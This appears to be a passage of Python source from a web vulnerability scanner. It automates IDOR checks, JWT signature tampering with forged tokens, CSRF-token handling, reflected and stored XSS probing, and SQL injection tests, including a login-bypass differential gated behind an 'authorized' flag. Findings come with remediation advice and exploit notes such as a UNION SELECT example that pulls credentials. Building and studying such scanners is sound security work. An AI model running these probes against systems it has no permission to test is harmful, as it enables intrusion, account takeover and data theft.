                             ("userid", "user_id", "id", "accountid",
                              "account_id") if k in c_fields), "")
                controls[label] = {
                    "id": cid, "status": c_status,
                    "success": success_state(c_body),
                    "record_id": c_id}
                if success_state(c_body) is True and \
                        c_id and c_id != own_id:
                    silent = False
                if label == "far_id" and \
                        success_state(c_body) is True:
                    silent = False
            if not silent:
                return oracle
            quote = next(
                (ln.strip()[:200] for ln in body.splitlines()
                 if str(other.get("name", "\0")) in ln
                 or (other_id and other_id in ln)), body[:200])
            emit_target = dict(target)
            emit_target["base_url"] = url
            self._emit_assignment(
                emit_target,
                title=f"IDOR: {param} @ {urlparse(template).path}",
                severity=Severity.HIGH,
                vuln_type=(f"IDOR (assignment {source} proof)"),
                payload=cand, status=status, body=body, quote=quote,
                delta=(f"Own record id={own_id or '?'} "
                       f"name={own.get('name', '?')!r}; template "
                       f"id={cand} ({source}) returned "
                       f"id={other_id or '?'} "
                       f"name={other.get('name', '?')!r}; own/far "
                       f"controls silent"),
                controls=controls,
                cwe="CWE-639",
                remediation="Enforce per-object authorization on "
                            "every record access.")
            return True
        return oracle

    async def _assignment_jwt_group(self, session, group, proxy,
                                    page_body, own_cookie="") -> None:
        """Assignment-form JWT tampering for one catalog page group.

        The token consumer is often a no-field form (token rides in
        a cookie set by a sibling issuer call wired in page JS), so
        this runs at group level from the primed page body rather
        than per fuzz target. Proof is differential: original,
        garbage-signature and no-token controls stay silent while a
        privilege-flipped forged token flips the success oracle.
        """
        from ..assignment_proof import find_jwts, issuer_candidates, \
            jwt_variants, page_forms, success_state

        if not group or not page_body:
            return
        page_url = group[0].get("page_url") or ""
        if not page_url:
            return
        forms = page_forms(page_body, page_url)
        if not forms:
            return

        async def fetch(method, url, data=None, cookie=""):
            self._requests_sent = getattr(self, "_requests_sent", 0) + 1
            headers = {"Cookie": cookie} if cookie else None
            try:
                cm = session.post(url, data=data or {}, proxy=proxy,
                                  headers=headers,
                                  allow_redirects=True) \
                    if method == "POST" else \
                    session.get(url, proxy=proxy, headers=headers,
                                allow_redirects=True)
                async with cm as resp:
                    body = await resp.text(errors="ignore")
                    cookies = resp.headers.getall("Set-Cookie", [])
                    return resp.status, body, cookies
            except (aiohttp.ClientError, asyncio.TimeoutError):
                return 0, "", []

        # Issuer calls are often wired in a page-referenced script,
        # not inline. Fetch same-origin scripts (bounded) and harvest
        # issuer paths from them, resolved against the page URL --
        # that is the base the browser would use.
        harvest = page_body
        script_srcs = re.findall(
            r'<script[^>]*\bsrc\s*=\s*["\']([^"\']+)["\']',
            page_body, re.IGNORECASE)
        fetched_scripts = 0
        for src in script_srcs:
            if fetched_scripts >= 3:
                break
            url = urljoin(page_url, src)
            if urlparse(url).netloc != urlparse(page_url).netloc:
                continue
            if any(lib in url.lower() for lib in
                   ("jquery", "bootstrap", "angular", "backbone",
                    "underscore", "require", "modernizr")):
                continue
            fetched_scripts += 1
            _st, js_body, _c = await fetch("GET", url)
            harvest += "\n" + js_body
        issuers = issuer_candidates(harvest, page_url)
        if not issuers and not find_jwts(page_body):
            return
        # Script fetches may have moved page context.
        await self._prime_page(session, group[0], proxy)

        # Token sources: (token, cookie_name, issuer_url)
        sources: List[Tuple[str, str, str]] = []
        for issuer in issuers[:4]:
            _st, body, set_cookies = await fetch("GET", issuer)
            for raw in set_cookies:
                m = re.match(r"\s*([^=;]+)=([^;]+)", raw)
                if m and find_jwts(m.group(2)):
                    sources.append((find_jwts(m.group(2))[0],
                                    m.group(1).strip(), issuer))
            for tok in find_jwts(body):
                sources.append((tok, "access_token", issuer))
        for tok in find_jwts(page_body):
            sources.append((tok, "access_token", page_url))
        # Dedupe by token, keep first (issuer-sourced preferred).
        seen_tok: Set[str] = set()
        sources = [s for s in sources
                   if not (s[0] in seen_tok or seen_tok.add(s[0]))][:3]
        if not sources:
            return
        # Issuer/form probes may have moved page context.
        await self._prime_page(session, group[0], proxy)

        issuer_parents = {re.sub(r"/[^/]+$", "", urlparse(u).path)
                          for u in issuers}
        emitted = getattr(self, "_jwt_emitted", None)
        if emitted is None:
            emitted = self._jwt_emitted = set()
        # Cookie-transport forms (issuer parent) first: they are the
        # proven consumer shape; token-field forms after.
        forms = sorted(forms, key=lambda f: (
            urlparse(f[1]).path not in issuer_parents,
            not any(re.search(r"token|jwt", x, re.I) for x in f[2])))
        tried = 0
        for method, action, fields in forms:
            if tried >= 3:
                break
            path = urlparse(action).path
            if re.search(r"(?:logout|signout|delete|destroy|remove|"
                         r"terminate|shutdown)(?:[/_\-.]|$)", path,
                         re.IGNORECASE):
                continue
            if action in emitted:
                continue
            token_fields = [f for f in fields
                            if re.search(r"token|jwt", f, re.I)]
            query_jwt = bool(find_jwts(action))
            cookie_form = path in issuer_parents
            if not (token_fields or query_jwt or cookie_form):
                continue
            tried += 1
            for token, cookie_name, issuer in sources[:2]:
                controls, forged = jwt_variants(
                    token, context=[urlparse(page_url).hostname or ""])
                if not forged:
                    continue
                transport = ("field:" + token_fields[0]
                             if token_fields else
                             "query" if query_jwt else
                             "cookie:" + cookie_name)

                async def send(value):
                    data = {f: "" for f in fields}
                    url = action
                    cookie = own_cookie
                    if token_fields:
                        data[token_fields[0]] = value or ""
                    elif query_jwt:
                        url = _JWT_IN_URL_RE.sub(value or "", action,
                                                 count=1)
                    else:
                        parts = [p.strip() for p in
                                 own_cookie.split(";") if p.strip()
                                 and not p.strip().startswith(
                                     cookie_name + "=")]
                        if value:
                            parts.append(f"{cookie_name}={value}")
                        cookie = "; ".join(parts)
                    return await fetch(method, url, data=data,
                                       cookie=cookie)

                control_results: Dict[str, Any] = {}
                silent = True
                for label, value in controls + [("no_token", "")]:
                    st, body, _c = await send(value)
                    control_results[label] = {
                        "status": st, "success": success_state(body)}
                    if success_state(body) is True:
                        silent = False
                if not silent:
                    continue
                for label, value in forged:
                    st, body, _c = await send(value)
                    if success_state(body) is not True:
                        control_results[label] = {
                            "status": st,
                            "success": success_state(body)}
                        continue
                    quote = next(
                        (ln.strip()[:200] for ln in body.splitlines()
                         if "true" in ln.lower()
                         or "congrat" in ln.lower()), body[:200])
                    emit_target = {
                        "base_url": action, "param": transport,
                        "method": method, "page_url": page_url,
                        "all_params": {}, "original": "",
                        "content_type": "form"}
                    self._emit_assignment(
                        emit_target,
                        title=f"JWT: {transport} @ {path}",
                        severity=Severity.CRITICAL,
                        vuln_type=(f"JWT tampering (assignment "
                                   f"{label} proof)"),
                        payload=f"<{label} token, redacted>",
                        status=st, body=body, quote=quote,
                        delta=(f"Token from {issuer} via {transport}; "
                               f"original/garbage/no-token controls "
                               f"success!=True; {label} forged token "
                               f"success=True"),
                        controls={**control_results,
                                  "issuer": issuer,
                                  "transport": transport},
                        cwe="CWE-347",
                        remediation="Verify JWT signatures with a "
                                    "pinned algorithm and strong key "
                                    "before trusting any claim.")
                    emitted.add(action)
                    break
                if action in emitted:
                    break

    _CSRF_FIELD_HINTS = ("csrf", "xsrf", "__requestverificationtoken",
                         "authenticity_token")

    async def _csrf_context(self, session, target, proxy):
        """Fresh CSRF field values + cookie token for a POST target.

        Django-style labs rotate/mask the hidden token and require
        the X-CSRFToken header to match the csrftoken cookie; a
        token captured at crawl time (or no header at all) makes
        every POST probe 403 and the lab input is never driven.
        Re-GET the form page once per target page and reuse.
        """
        all_params = target.get("all_params") or {}
        csrf_fields = [k for k in all_params
                       if any(h in k.lower()
                              for h in self._CSRF_FIELD_HINTS)]
        csrf_header = target.get("csrf_header") or ""
        if not csrf_fields and not csrf_header:
            return {}, ""
        cache = getattr(self, "_csrf_cache", None)
        if cache is None:
            cache = self._csrf_cache = {}
        page_url = target.get("page_url") or target["base_url"]
        if page_url in cache:
            return cache[page_url]
        field_values: Dict[str, str] = {}
        cookie_token = ""
        # Token already in the operator cookie (JS getCookie shape):
        # enough for header-only flows without a refresh fetch.
        settings_cookie = "; ".join(filter(None, [
            getattr(self._settings, "custom_cookies", "") or "",
            getattr(self._settings, "auth_cookie", "") or ""]))
        for part in settings_cookie.split(";"):
            part = part.strip()
            if part.startswith(("csrftoken=", "csrf_token=", "_csrf=")):
                cookie_token = part.split("=", 1)[1]
        if csrf_fields:
            try:
                async with session.get(
                        page_url, allow_redirects=True,
                        proxy=proxy) as resp:
                    body = await resp.text(errors="ignore")
                    for raw_cookie in resp.headers.getall(
                            "Set-Cookie", []):
                        m = re.match(
                            r"\s*(csrftoken|csrf_token|_csrf)=([^;]+)",
                            raw_cookie)
                        if m:
                            cookie_token = m.group(2)
                    for field in csrf_fields:
                        m = re.search(
                            r'name=["\']' + re.escape(field) +
                            r'["\'][^>]*value=["\']([^"\']*)["\']', body) \
                            or re.search(
                                r'value=["\']([^"\']*)["\'][^>]*name=["\']'
                                + re.escape(field) + r'["\']', body)
                        if m:
                            field_values[field] = m.group(1)
            except (aiohttp.ClientError, asyncio.TimeoutError):
                pass
        cache[page_url] = (field_values, cookie_token)
        return cache[page_url]

    async def _dispatch_target_probe(
        self,
        session: aiohttp.ClientSession,
        target: Dict,
        payload: str,
        proxy: Optional[str],
        allow_redirects: bool = True,
        overrides: Optional[Dict[str, str]] = None,
        headers: Optional[Dict[str, str]] = None,
    ) -> Tuple[int, Dict[str, str], str, str]:
        status, headers_out, body, url, _final = \
            await self._dispatch_probe_full(
                session, target, payload, proxy,
                allow_redirects=allow_redirects, overrides=overrides,
                headers=headers)
        return status, headers_out, body, url

    async def _dispatch_probe_full(
        self,
        session: aiohttp.ClientSession,
        target: Dict,
        payload: str,
        proxy: Optional[str],
        allow_redirects: bool = True,
        overrides: Optional[Dict[str, str]] = None,
        headers: Optional[Dict[str, str]] = None,
    ) -> Tuple[int, Dict[str, str], str, str, str]:
        """Dispatch a probe; also returns the final URL after redirects.

        ``overrides`` replaces sibling form fields (e.g. the password
        field during an auth-bypass differential) in the same request.
        """
        delay = float(getattr(self._settings, "delay", 0.0) or 0.0)
        if delay > 0:
            await asyncio.sleep(delay)

        method = target.get("method", "GET").upper()
        content_type = target.get("content_type", "query")
        base_url = target["base_url"]
        all_params = dict(target.get("all_params") or {})
        all_params[target["param"]] = payload
        if overrides:
            # A None override removes the field entirely
            # (verification-field-removal auth-bypass differential).
            for _k, _v in overrides.items():
                if _v is None:
                    all_params.pop(_k, None)
                else:
                    all_params[_k] = _v

        req_headers: Dict[str, str] = dict(headers or {})
        if method == "POST":
            field_values, cookie_token = await self._csrf_context(
                session, target, proxy)
            for field, value in field_values.items():
                if field != target["param"]:
                    all_params[field] = value
            header_name = target.get("csrf_header") or (
                "X-CSRFToken" if cookie_token else "")
            token = cookie_token or next(
                iter(field_values.values()), "")
            if header_name and token:
                req_headers[header_name] = token
            if cookie_token:
                # Keep the Cookie header in sync with a refreshed
                # csrftoken so header==cookie checks pass.
                base_cookie = "; ".join(filter(None, [
                    getattr(self._settings, "custom_cookies", "") or "",
                    getattr(self._settings, "auth_cookie", "") or ""]))
                parts = [p.strip() for p in base_cookie.split(";")
                         if p.strip() and not p.strip().startswith(
                             ("csrftoken=", "csrf_token=", "_csrf="))]
                parts.append(f"csrftoken={cookie_token}")
                req_headers["Cookie"] = "; ".join(parts)

        if method == "POST":
            effective_url = base_url
            if content_type == "json":
                cm = session.post(base_url, json=all_params, headers=req_headers or None, allow_redirects=allow_redirects, proxy=proxy)
            else:
                cm = session.post(base_url, data=all_params, headers=req_headers or None, allow_redirects=allow_redirects, proxy=proxy)
        else:
            effective_url = _inject_param(base_url, all_params, target["param"], payload)
            cm = session.get(effective_url, headers=req_headers or None, allow_redirects=allow_redirects, proxy=proxy)

        self._requests_sent = getattr(self, "_requests_sent", 0) + 1
        _fam = _FAMILY_CTX.get()
        if _fam:
            _fc = getattr(self, "_family_requests", None)
            if _fc is None:
                _fc = self._family_requests = {}
            _fc[_fam] = _fc.get(_fam, 0) + 1
        async with cm as resp:
            body = await resp.text(errors="ignore")
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            self._record_response_anomalies(
                status=resp.status,
                body=body,
                url=effective_url,
                metadata={"method": method, "parameter": target.get("param", "")},
            )
            return (resp.status, resp_headers, body, effective_url,
                    str(resp.url))

    # ------------------------------------------------------------------
    # XSS Testing
    # ------------------------------------------------------------------

    async def _get_baseline(
        self,
        session: aiohttp.ClientSession,
        target: Dict,
        proxy: Optional[str],
        baseline_cache: Optional[Dict[Any, Tuple[int, Dict[str, str], str, str]]] = None,
    ) -> Tuple[int, Dict[str, str], str, str]:
        """Fetch or reuse cached baseline response for a target across checks.

        Keyed by the exact benign request (method, URL, full field
        set at original values), so sibling parameters of one form
        share a single baseline fetch instead of one per parameter.
        """
        cache_key = None
        if baseline_cache is not None:
            fields = dict(target.get("all_params") or {})
            fields[target["param"]] = target.get("original", "")
            cache_key = (
                str(target.get("method", "GET")).upper(),
                target["base_url"],
                str(target.get("content_type", "query")),
                tuple(sorted(fields.items())),
            )
            if cache_key in baseline_cache:
                return baseline_cache[cache_key]
        result = await self._dispatch_target_probe(
            session, target, target.get("original", ""), proxy, allow_redirects=True,
        )
        if baseline_cache is not None and cache_key is not None:
            baseline_cache[cache_key] = result
        return result

    async def _test_xss(self, session, sem, target, proxy) -> None:
        """Test for reflected XSS by injecting payloads and checking reflection.

        For non-GET (stored-content candidate) targets, also sends and records a
        unique canary probe for subsequent permanent-XSS rescanning.
        """
        method = str(target.get("method", "GET") or "GET").upper()
        is_stored_candidate = method in ("POST", "PUT", "PATCH")
        # Persistent XSS also rides GET parameters (?comment=<svg…>
        # stored server-side, rendered on the bare page). Record a
        # unique-canary stored probe for every target; the rescan
        # revisits the bare submit URL and only verbatim persistence
        # counts, so reflected-only endpoints stay clean.
        stored_canary = f"wrsxss{secrets.token_hex(6)}"
        stored_recorded = False

        async def _body() -> None:
            nonlocal stored_recorded
            _identical_bodies = 0
            _prev_body = None
            for idx, payload in enumerate(_XSS_PAYLOADS):
                probe_canary = _XSS_CANARY
                probe_payload = payload
                if idx == 0:
                    probe_canary = stored_canary
                    probe_payload = payload.replace(_XSS_CANARY, stored_canary)
                try:
                    status, resp_headers, body, url = await self._dispatch_target_probe(
                        session, target, probe_payload, proxy, allow_redirects=True,
                    )
                    if idx == 0 and not stored_recorded:
                        stored_recorded = True
                        loc = resp_headers.get("location", "")
                        redirect_url = urljoin(target["base_url"], loc) if loc else ""
                        if not hasattr(self, "_stored_probes"):
                            self._stored_probes = []
                        self._stored_probes.append({
                            "canary": stored_canary,
                            "payload": probe_payload,
                            "submit_url": target["base_url"],
                            "method": method,
                            "parameter": target.get("param", ""),
                            "content_type": target.get("content_type", "form"),
                            "redirect_url": redirect_url,
                            "submit_status": status,
                            "submit_body_had_canary": stored_canary in body,
                            "submitted_at": time.time(),
                        })

                    if 300 <= status < 400:
                        continue
                    # Ignored parameter: identical body, no canary,
                    # twice in a row -- remaining contexts cannot
                    # reflect either. Stop burning capped requests.
                    # Stored candidates too: persistence is already
                    # covered by the recorded idx-0 canary probe, so
                    # identical no-canary responses only prove the
                    # reflected variants cannot reflect.
                    if probe_canary not in body:
                        norm = _norm_body(body, probe_payload,
                                          probe_canary)
                        if _prev_body is not None and norm == _prev_body:
                            _identical_bodies += 1
                            if _identical_bodies >= 1:
                                return
                        _prev_body = norm
                    ct = resp_headers.get("content-type", "").lower()
                    if ct and not any(t in ct for t in ("html", "xhtml", "xml", "svg")):
                        # JSON/plain API: reflection is not executable
                        # here; remaining XSS payloads would only burn
                        # capped requests. HTML fragments mislabeled
                        # text/plain are the exception: the client
                        # inserts them via innerHTML, so unencoded
                        # markup executes in the app DOM. Stored
                        # candidates keep going either way (the canary
                        # may render elsewhere later).
                        from ..validation.xss import is_html_fragment
                        if not is_html_fragment(body):
                            if not is_stored_candidate:
                                return
                            continue

                    # Check if our canary appears in response body
                    if probe_canary in body:
                        _enc_markers = ("&lt;", "&#60;", "&#x3c;", "\\u003c", "\\x3c")
                        _dangerous_patterns = (
                            f"<img src=x onerror={probe_canary}>",
                            f"<svg onload={probe_canary}>",
                            f"<script>{probe_canary}</script>",
                            f"javascript:{probe_canary}",
                            f'onmouseover="{probe_canary}',
                            f"onerror={probe_canary}",
                        )
                        reflected_dangerous = False
                        for _dp in _dangerous_patterns:
                            _start = 0
                            while True:
                                _idx = body.find(_dp, _start)
                                if _idx < 0:
                                    break
                                if _dp.startswith("<"):
                                    reflected_dangerous = True
                                    break
                                _prefix = body[max(0, _idx - 80):_idx].lower()
                                _last_enc = max((_prefix.rfind(enc) for enc in _enc_markers), default=-1)
                                _is_match_encoded = _last_enc >= 0 and (
                                    "&gt;" not in _prefix[_last_enc:] and ">" not in _prefix[_last_enc:]
                                )
                                if not _is_match_encoded:
                                    reflected_dangerous = True
                                    break
                                _start = _idx + 1
                            if reflected_dangerous:
                                break
                        _head_dangerous = reflected_dangerous
                        from ..validation.xss import _find_executable_xss_context

                        prefix_slice = body.split(probe_canary)[0][-80:].lower()
                        is_encoded = any(
                            enc in prefix_slice
                            for enc in ("&lt;", "&#60;", "&#x3c;", "\\u003c", "\\x3c")
                        )
                        if "javascript:" in probe_payload.lower():
                            expect_ctx = "javascript_uri"
                        elif "<script>" in probe_payload.lower():
                            expect_ctx = "script"
                        else:
                            expect_ctx = "event_handler"
                        exec_ctx = _find_executable_xss_context(
                            body, probe_canary, probe_payload, expect_context=expect_ctx
                        )
                        reflected_dangerous = bool(exec_ctx)
                        if not reflected_dangerous and _head_dangerous:
                            # Pattern reflected unencoded, but ensure at least one
                            # occurrence is outside non-executable containers
                            # (textarea/title), which the FP lane correctly rejects.
                            _lower = body.lower()
                            for _dp in _dangerous_patterns:
                                _start = 0
                                while True:
                                    _idx = _lower.find(_dp.lower(), _start)
                                    if _idx < 0:
                                        break
                                    _before = _lower[:_idx]
                                    _inert = False
                                    for _tag in ("textarea", "title"):
                                        if _before.rfind(f"<{_tag}") > _before.rfind(f"</{_tag}>"):
                                            _inert = True
                                    if not _inert:
                                        reflected_dangerous = True
                                        break
                                    _start = _idx + 1
                                if reflected_dangerous:
                                    break

                        if reflected_dangerous:
                            confidence = "LIKELY"
                            desc = (f"Reflected XSS candidate. Payload reflected in executable context. "
                                    f"Parameter '{target['param']}' directly injects into HTML without sanitization.")
                        else:
                            confidence = "POSSIBLE"
                            desc = (f"XSS canary reflected in response but may be HTML/JS-encoded. "
                                    f"Parameter '{target['param']}' reflects user input — manual verification needed.")

                        self._add_finding(Finding(
                            severity=Severity.HIGH if confidence == "LIKELY" else Severity.MEDIUM,
                            category="vulns",
                            title=f"XSS: {target['param']} @ {urlparse(target['base_url']).path}",
                            description=desc,
                            evidence=f"Payload: {probe_payload}\nURL: {url[:200]}\nReflection found in response body",
                            url=url[:2000],
                            confidence=confidence,
                            remediation="Sanitize all user input on output. Use Content-Security-Policy header. "
                                        "Encode with context-appropriate escaping (HTML entities, JS escaping, URL encoding).",
                            metadata={
                                "vuln_type": "Reflected XSS",
                                "parameter": target["param"],
                                "payload": probe_payload,
                                "method": target.get("method", "GET"),
                                "original": target.get("original", ""),
                                "exploit": f"Inject {probe_payload} into '{target['param']}' parameter. "
                                           f"Payload executes JavaScript in victim's browser when they visit the crafted URL. "
                                           f"Attacker can steal session cookies, redirect to phishing, or perform actions as the victim.",
                                "impact": "Session hijacking, credential theft, defacement, phishing",
                                "cwe": "CWE-79",
                                "owasp": "A03:2021 Injection",
                                "time_to_exploit": "~2 minutes",
                            },
                        ))
                        return  # One XSS per param is enough

                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue

        if sem is not None:
            async with sem:
                await _body()
        else:
            await _body()

    # ------------------------------------------------------------------
    # SQL Injection Testing
    # ------------------------------------------------------------------

    async def _test_sqli(self, session, sem, target, proxy, baseline_cache=None) -> None:
        """Test for SQL injection by detecting error messages and boolean differences."""
        async def _body() -> None:
            # Auth-form targets: every SQLi payload against a login
            # form is a credential attempt, so the whole check is
            # authorized-gated there (generic error/boolean payloads
            # included, not just the bypass differential).
            from ..injection_probes import pick_auth_fields
            auth_fields = pick_auth_fields(
                target["param"], target.get("all_params") or {},
                urlparse(target["base_url"]).path)
            if auth_fields and not getattr(
                    self._settings, "authorized", False):
                # Visible skip: a silent return reads as "tested,
                # clean" (wave47 PyGoat lab class looked lost vs a
                # pre-gate run). Log once per form, like the other
                # authorized-gated scanners log their skips.
                logged = getattr(self, "_auth_sqli_gate_logged", None)
                if logged is None:
                    logged = self._auth_sqli_gate_logged = set()
                gate_key = (target.get("method", "GET"),
                            target["base_url"])
                if gate_key not in logged:
                    logged.add(gate_key)
                    self._log(
                        "auth-form SQLi skipped for "
                        f"{urlparse(target['base_url']).path}: credential "
                        "attempts require --authorized")
                return
            orig_val = target.get("original", "") or "1"
            # Placeholder originals ("test") poison numeric contexts:
            # id=test itself raises a SQL conversion error, making
            # every error oracle look ambient. Use a typed benign
            # baseline for id-like parameters.
            typed_numeric = bool(re.search(
                r"(?:^|_)(?:id|uid|pid|num|number|count|qty|amount|"
                r"price|age|year|page|limit|offset)$",
                target["param"], re.IGNORECASE)) or \
                target["param"].lower().endswith("id")
            if orig_val in ("test", "wrcontrol123") and typed_numeric:
                orig_val = "1"
            try:
                if orig_val != (target.get("original", "") or "1"):
                    baseline_status, _, baseline_body, _ = \
                        await self._dispatch_target_probe(
                            session, target, orig_val, proxy,
                            allow_redirects=True)
                else:
                    baseline_status, _, baseline_body, _ = \
                        await self._get_baseline(
                            session, target, proxy,
                            baseline_cache=baseline_cache,
                        )
                baseline_len = len(baseline_body)
            except Exception:
                return

            # Negative controls (lazy): a benign value must NOT produce
            # the SQL error, and neither must an escaped-quote value in
            # a string context (``apple''`` inside quotes is a literal).
            # If either does, the "error" is ambient (error page
            # template, WAF text) and error-based hits are noise.
            # A numeric original is the exception: ``1''`` is itself
            # malformed numeric SQL, so its error confirms the numeric
            # injection surface rather than ambient text -- only the
            # benign control can suppress there, otherwise every
            # numeric error-only candidate is swallowed.
            control_has_error: Optional[bool] = None

            async def _control_has_sql_error() -> bool:
                nonlocal control_has_error
                if control_has_error is None:
                    control_has_error = False
                    # Typed benign control: a text control in a
                    # numeric context errors by conversion, which
                    # would suppress every real error oracle.
                    controls = ["2"] if re.fullmatch(
                        r"[+-]?\d+(?:\.\d+)?", orig_val) \
                        else ["wrcontrol123"]
                    if not re.fullmatch(r"[+-]?\d+(?:\.\d+)?", orig_val):
                        controls.append(f"{orig_val}''")
                    for control_val in controls:
                        try:
                            _, _, c_body, _ = await self._dispatch_target_probe(
                                session, target, control_val, proxy,
                                allow_redirects=True,
                            )
                        except (aiohttp.ClientError, asyncio.TimeoutError):
                            continue
                        if _SQLI_ERROR_PATTERNS.search(c_body):
                            control_has_error = True
                            break
                return control_has_error

            def _sqli_finding(payload: str, desc_name: str, evidence: str,
                              url: str, extra_meta: Dict[str, Any]) -> Finding:
                meta: Dict[str, Any] = {
                    "vuln_type": f"SQL Injection ({desc_name})",
                    "parameter": target["param"],
                    "payload": payload,
                    "original": target.get("original", ""),
                    "method": target.get("method", "GET"),
                    "content_type": target.get("content_type", "query"),
                    "all_params": dict(target.get("all_params") or {}),
                    "exploit": f"Inject SQL payloads into '{target['param']}' parameter. "
                               f"Error-based: extract data via error messages. "
                               f"UNION-based: SELECT data from other tables. "
                               f"Example: ' UNION SELECT username,password FROM users--",
                    "impact": "Full database access — read/write/delete all data, potential RCE via xp_cmdshell or INTO OUTFILE",
                    "cwe": "CWE-89",
                    "owasp": "A03:2021 Injection",
                    "time_to_exploit": "~5 minutes with sqlmap",
                }
                meta.update(extra_meta)
                return Finding(
                    severity=Severity.CRITICAL,
                    category="vulns",
                    title=f"SQLi: {extra_meta.get('parameter') or target['param']} @ {urlparse(target['base_url']).path}",
                    description=f"SQL injection candidate via {desc_name} detection. "
                                f"Parameter '{extra_meta.get('parameter') or target['param']}' passes unsanitized input to SQL query.",
                    evidence=evidence,
                    url=url[:2000],
                    confidence="LIKELY",
                    remediation="Use parameterized queries (prepared statements) for ALL database interactions. "
                                "Never concatenate user input into SQL strings. Use an ORM.",
                    metadata=meta,
                )

            # Auth-form SQLi bypass differential. Credential attempts
            # are authorized-gated: without authorized=True no bypass
            # payload is sent to a login form at all. The baseline is
            # a benign nonexistent identity (never a guessed real
            # credential): classic form apps re-render silently on
            # empty fields, so an original-value baseline carries no
            # denial signal and a marker-gated check never runs.
            # Success is judged relative to that denied baseline
            # (final URL after redirects + markers) with a
            # false-condition control; see app.injection_probes.
            from ..injection_probes import (
                AUTH_BYPASS_PAIRS, AuthResponse, auth_bypass_confirmed,
            )
            if auth_fields:
                identity_field, password_field = auth_fields
                # Ownership: the identity target drives the form's
                # auth differential (same rule as _assignment_probe);
                # sibling targets (password) run their own generic
                # probes instead. Letting whichever sibling arrived
                # first claim the per-form dedupe made param coverage
                # scheduling-dependent: a password target that won
                # emitted the username auth finding, returned, and
                # never error-probed password, while username was
                # then probed a second time (wave48 PyGoat). A lone
                # sibling (identity target capped/filtered out, or
                # no registry) still drives the differential.
                registry = getattr(self, "_sqli_target_params", None)
                identity_key = (
                    str(target.get("method", "GET")).upper(),
                    str(target["base_url"]).rstrip("/"),
                    identity_field)
                owns_auth = (
                    target["param"] == identity_field
                    or not registry
                    or identity_key not in registry)
                dedupe_key = (target.get("method", "GET"),
                              target["base_url"], identity_field)
                done = getattr(self, "_auth_bypass_done", None)
                if done is None:
                    done = self._auth_bypass_done = set()
                if owns_auth and dedupe_key not in done:
                    done.add(dedupe_key)
                    probe_target = dict(target)
                    probe_target["param"] = identity_field
                    benign_user = "wr_no_such_user_" + secrets.token_hex(4)
                    benign_pass = "WrWrong!" + secrets.token_hex(4)

                    # Isolated session: the shared scanner jar is
                    # being fuzzed concurrently by other targets; a
                    # stray authenticated (or logged-out) session
                    # would poison the denied baseline. Credential
                    # differentials get their own cookie jar.
                    auth_session = aiohttp.ClientSession(trust_env=True, 
                        cookie_jar=aiohttp.CookieJar(unsafe=True),
                        trace_configs=aiohttp_trace_configs(),
                        timeout=aiohttp.ClientTimeout(
                            total=min(self._settings.timeout, 10)),
                        connector=lab_connector(),
                        headers=self._build_headers(),
                        max_line_size=131072, max_field_size=131072)

                    async def _auth_probe(value):
                        overrides = {}
                        if password_field:
                            overrides[password_field] = benign_pass
                        st, _h, bd, _u, final = \
                            await self._dispatch_probe_full(
                                auth_session, probe_target, value, proxy,
                                allow_redirects=True,
                                overrides=overrides)
                        return AuthResponse(st, final, bd)

                    auth_baseline = None
                    for _attempt in (1, 2):
                        try:
                            auth_baseline = await _auth_probe(benign_user)
                            break
                        except (aiohttp.ClientError,
                                asyncio.TimeoutError):
                            auth_baseline = None
                    auth_confirmed = False
                    if auth_baseline is not None and \
                            auth_baseline.looks_denied():
                        for true_payload, false_payload in \
                                AUTH_BYPASS_PAIRS:
                            try:
                                t_resp = await _auth_probe(true_payload)
                                if not t_resp.is_success_vs(auth_baseline):
                                    continue
                                f_resp = await _auth_probe(false_payload)
                            except (aiohttp.ClientError,
                                    asyncio.TimeoutError):
                                continue
                            if not auth_bypass_confirmed(
                                    auth_baseline, t_resp, f_resp):
                                continue
                            self._add_finding(_sqli_finding(
                                true_payload,
                                "auth-bypass differential",
                                f"Baseline (benign nonexistent user): "
                                f"HTTP {auth_baseline.status} "
                                f"{auth_baseline.path} (denied)\n"
                                f"Payload: {true_payload} -> HTTP "
                                f"{t_resp.status} {t_resp.path} "
                                f"(auth success)\n"
                                f"Control: {false_payload} -> HTTP "
                                f"{f_resp.status} {f_resp.path} (denied)",
                                target["base_url"],
                                {"payload_true": true_payload,
                                 "payload_false": false_payload,
                                 "auth_form": True,
                                 "identity_field": identity_field,
                                 "password_field": password_field,
                                 "parameter": identity_field},
                            ))
                            auth_confirmed = True
                            break
                    await auth_session.close()
                    if auth_confirmed and \
                            target["param"] == identity_field:
                        return
                    # A lone sibling that drove the form's auth
                    # differential falls through: its own param
                    # still needs the generic probes below.

            # Test error-based SQLi (incl. UNION column-count oracle)
            status_oracle: Optional[Tuple[str, int, str]] = None
            _identical_to_baseline = 0
            _perturbed = False
            _baseline_norm = _norm_body(baseline_body, orig_val)
            for _idx, (payload, desc_name) in enumerate(
                    _SQLI_ERROR_PAYLOADS):
                # Core breakers (quote/boolean, first 7) perturbed
                # nothing at all -- echo-normalized. A parameterized
                # or ignored parameter treats UNION/stacked/boolean
                # payloads as literals too; skip the tail.
                if _idx == 7 and not _perturbed:
                    return
                try:
                    p_status, _, body, url = await self._dispatch_target_probe(
                        session, target, payload, proxy, allow_redirects=True,
                    )

                    if p_status != baseline_status or \
                            _norm_body(body, payload) != _baseline_norm:
                        _perturbed = True
                    # Ignored/parameterized parameter: quote breakers
                    # change nothing at all. After three identical
                    # responses the UNION/boolean families cannot
                    # diverge either -- stop here.
                    if p_status == baseline_status and \
                            _norm_body(body, payload) == _baseline_norm:
                        _identical_to_baseline += 1
                        if _identical_to_baseline >= 3:
                            return
                    match = _SQLI_ERROR_PATTERNS.search(body)
                    if match and not _SQLI_ERROR_PATTERNS.search(baseline_body):
                        if await _control_has_sql_error():
                            break  # ambient error text; not an oracle
                        self._add_finding(_sqli_finding(
                            payload,
                            f"error-based: {desc_name}",
                            f"Payload: {payload}\nSQL Error: {match.group(0)[:200]}\nURL: {url[:200]}",
                            url,
                            {"sql_error": match.group(0)[:200]},
                        ))
                        return  # One SQLi per param is enough
                    # Masked-error oracle candidate: a single-quote
                    # breaker 5xxs while baseline is clean. Many apps
                    # (parenthesized LIKE search) mask the SQL error
                    # behind a generic 500, so the status differential
                    # is the only error signal; controls below decide.
                    if (status_oracle is None and p_status >= 500
                            and baseline_status < 500 and "'" in payload):
                        status_oracle = (payload, p_status, url)

                except (aiohttp.ClientError, asyncio.TimeoutError):
                    continue

            # Masked-error status differential, control-gated: benign,
            # escaped-quote (apple'' is a literal inside quotes) and
            # double-quote controls must all stay clean. An app that
